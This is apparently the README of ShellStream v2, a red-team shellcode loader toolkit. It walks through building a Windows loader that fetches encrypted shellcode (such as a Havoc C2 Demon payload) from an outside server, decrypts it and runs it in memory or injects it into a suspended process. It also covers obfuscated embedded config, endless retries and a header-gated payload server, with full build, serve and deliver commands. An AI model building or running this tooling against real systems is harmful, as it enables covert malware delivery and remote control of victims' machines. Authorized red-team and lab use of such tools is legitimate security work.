# ShellStream v2

Staged shellcode loader + operator toolkit for authorized red-team engagements,
labs and CTFs. Originally a small proof of concept for remote shellcode loading
with Havoc C2; v2 turns it into a clean, working project with a CLI, a local
web builder, encrypted payloads and a dedicated payload server.

> Use only on systems you own or are explicitly authorized to test.

## What's in the box

| Path | Purpose |
| --- | --- |
| `loader/` | C++17 Windows x64 loader: fetch → decrypt → verify → execute in memory |
| `builder/` | Python builder (zero mandatory deps): encrypt shellcode, generate obfuscated config, compile `loader.exe` |
| `server/` | Minimal HTTP payload server with optional required header and access logs |
| `tests/` | Unit + integration tests (crypto vectors, codegen, MinGW build, server, web API) |
| `docs/` | [Architecture](docs/ARCHITECTURE.md) and [roadmap](docs/PLAN.md) |
| `shellstream.py` | Repo-local launcher; no installation needed |

## What was fixed from v1

The old repo was a few divergent copies of one file with broken variants:

- `CSE.cpp` didn't compile (`PORT` undefined), allocated RWX memory and never
  called the shellcode — it just returned.
- `CFO/CFO_CSE.cpp` and `ADV_CFO_CSE.cpp` had the same `PORT` issue, allocated
  RWX, and the "advanced" version executed the shellcode 10 times or in an
  infinite loop; neither version closed WinHTTP handles, and payload buffers
  were reused across retries (corrupting partial downloads).
- The "control flow obfuscation" used `rand() % 2 == 0 || true` opaque
  predicates and dead code that compilers optimize away; string obfuscation
  was listed as not working.
- Everything was hardcoded (IP, path, XOR key) with a `compile.bat` full of
  machine-specific VS2019 paths and no builder or server.

v2 replaces all of that with a modular loader, a real builder (CLI + web UI),
proper crypto/validation, and tests.

## Requirements

- **Python 3.9+** for the builder and server (stdlib only; the optional
  `cryptography` package is used automatically to speed up AES encryption).
- **Windows x64 target.** Build the loader with either:
  - **MinGW-w64** (`x86_64-w64-mingw32-g++`) on Linux/macOS/Windows, or
  - **MSVC Build Tools** on Windows (`cl.exe` / `vswhere.exe` + `vcvars64.bat`).

## Quick start

### 1. Get raw shellcode

Generate Windows x64 shellcode with your framework — for Havoc, export raw
shellcode from a Demon x64 payload (`.bin`). Any position-independent raw
shellcode works.

### 2. Build the loader + encrypted payload

```bash
python3 shellstream.py build \
  --shellcode demon.x64.bin \
  --host 10.10.14.5 \
  --port 8080 \
  --path /payload.bin \
  --enc aes \
  --method thread \
  --out dist
```

Output (`dist/`):

- `loader.exe` — compiled loader with the config embedded and obfuscated
- `payload.bin` — encrypted SSP1 payload to serve
- `build.json` — redacted build manifest (no key or header value)

Optional custom request header (wrong requests get 404 from the server):

```bash
python3 shellstream.py build \
  --shellcode demon.x64.bin --host 10.10.14.5 --port 8080 \
  --path /stage.bin --header "X-Token: change-me" --out dist
```

The encryption key is generated randomly per build unless you pass `--key`
(hex). Keys are embedded in the loader (obfuscated) and never written to
`build.json`.

### 3. Serve only the encrypted payload

```bash
python3 server/serve.py \
  --payload dist/payload.bin \
  --port 8080 \
  --path /payload.bin
```

With the custom header:

```bash
python3 server/serve.py \
  --payload dist/payload.bin --port 8080 --path /stage.bin \
  --header "X-Token: change-me"
```

The server answers only `GET`/`HEAD` on the configured path with a matching
header (if configured); everything else gets `404`. Do **not** serve the whole
`dist/` directory.

### 4. Deliver and run `loader.exe`

On the target, `loader.exe` requests the payload, retries on failure (5 s
default, forever unless `--max-attempts` is set), decrypts it, verifies the
CRC32, maps it RW → RX and runs it with the selected method.

## Builder options

| CLI flag | Web field | Default | Notes |
| --- | --- | --- | --- |
| `--shellcode` | file drop | — | Raw shellcode, 1 byte .. 64 MiB |
| `--host` | Host | — | Payload server host/IP |
| `--port` | Port | `8080` | 1..65535 |
| `--path` | Path | `/payload.bin` | Must start with `/` |
| `--https` | Use HTTPS | off | WinHTTP `WINHTTP_FLAG_SECURE` |
| `--user-agent` | User-Agent | Chrome UA | HTTP User-Agent |
| `--header` | Custom header name/value | none | Sent with the request; pair with server `--header` |
| `--enc` | Algorithm | `aes` | `aes` (AES-256-CBC), `xor`, or `none` |
| `--key` | Key (hex) | random | AES: 32 bytes (64 hex); XOR: 1..256 bytes |
| `--method` | Method | `thread` | `self`, `thread`, or `spawn` |
| `--target` | Target process | `notepad.exe` | Used by `spawn`; created suspended, injected, resumed |
| `--retry-delay` | Retry delay (s) | `5` | Seconds between failed downloads (min 0.1) |
| `--max-attempts` | Max attempts | `0` | `0` = retry forever |
| `--out` | — | `dist` | Output directory |
| `--compiler` | — | `auto` | `auto`, `mingw`, `msvc` |
| `--no-compile` | — | off | Write `payload.bin` + `generated/config_generated.h` only (does not contain a loader) |
| `--debug` | — | off | Compile with `SS_DEBUG` (`OutputDebugStringW` logs) |

### Execution methods

- **`thread`** (default): copies shellcode to RW memory, switches to RX, calls
  it in a new thread and waits. The loader stays alive afterwards, so threads
  spawned by the shellcode are not torn down when its entry returns.
- **`self`**: same memory setup, calls shellcode directly on the loader thread,
  then keeps the process alive.
- **`spawn`**: creates the target process suspended (`CreateProcessW` with
  `CREATE_SUSPENDED`), allocates/writes/protects memory remotely, starts a
  remote thread, resumes the target process and waits on the injected thread.

## Local web UI

```bash
python3 shellstream.py web --port 5000
# open http://127.0.0.1:5000
```

Drag in a shellcode file, fill transport/encryption/execution settings, click
**Encrypt & Build Loader**. The page shows the build log, downloadable files
(`loader.exe`, `payload.bin`, `build.json`) and a ready-to-run `serve.py`
command. The UI binds to `127.0.0.1` by default and accepts builds only from the
local machine; build outputs are stored under `--builds-dir`.

## Install the `shellstream` command (optional)

```bash
pip install -e builder
shellstream build --help
shellstream web
shellstream serve --payload dist/payload.bin
shellstream inspect --payload dist/payload.bin
```

Without installing, use `python3 shellstream.py <command>` from the repo root.

## Manual loader build (CMake)

The builder is the recommended path because it bakes your config into the
binary. For a quick manual build:

```bash
# Cross-compile from Linux
cmake -S . -B build \
  -DCMAKE_SYSTEM_NAME=Windows \
  -DCMAKE_CXX_COMPILER=x86_64-w64-mingw32-g++
cmake --build build

# Or from an MSVC Developer Command Prompt on Windows
cmake -S . -B build
cmake --build build --config Release
```

Without a generated config the loader uses the placeholder defaults in
`loader/src/config.cpp` (127.0.0.1:8080, `/payload.bin`, XOR with
`ShellStream-dev-key`). To compile with a builder-generated header:

```bash
python3 shellstream.py build --shellcode sc.bin --host 10.0.0.5 --out dist --no-compile
cmake -S . -B build -DSS_GENERATED_CONFIG_DIR=dist/generated ...
```

## How it works

The builder encrypts shellcode into the **SSP1** container
(`magic | algo | size | CRC32 | IV | ciphertext`) and writes a C++ header with
the target host/path/key/options encoded as XOR-obfuscated UTF-16 arrays. The
loader decodes the config at runtime, fetches the blob with WinHTTP (retrying
as configured), decrypts with BCrypt AES-256-CBC (or XOR/none), verifies the
plaintext CRC32, maps the shellcode `PAGE_READWRITE` → `PAGE_EXECUTE_READ`, and
executes it.

See [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) for details and extension
points. Next features are tracked in [docs/PLAN.md](docs/PLAN.md).

## Tests

```bash
python3 -m unittest discover -s tests -v
```

The suite covers AES FIPS-197 / NIST CBC vectors, SSP1 container encoding,
config header obfuscation round-trips, validation rules, payload server access
control, the web build API, and a full MinGW cross-compile when
`x86_64-w64-mingw32-g++` is available.

## Notes

- Payload encryption protects staged shellcode in transit/storage; the loader
  embeds its own key, so it is not a substitute for HTTPS or access control when
  the loader binary itself is exposed. Use `--https` (with a trusted cert on the
  target) and a custom header token where possible.
- Only serve `payload.bin`. `build.json` contains redacted metadata and
  `generated/config_generated.h` (`--no-compile`) contains the key.
- Legacy v1 files (`CSE.cpp`, `CFO/`, `compile.bat`) were removed; they remain
  in git history if needed for reference.
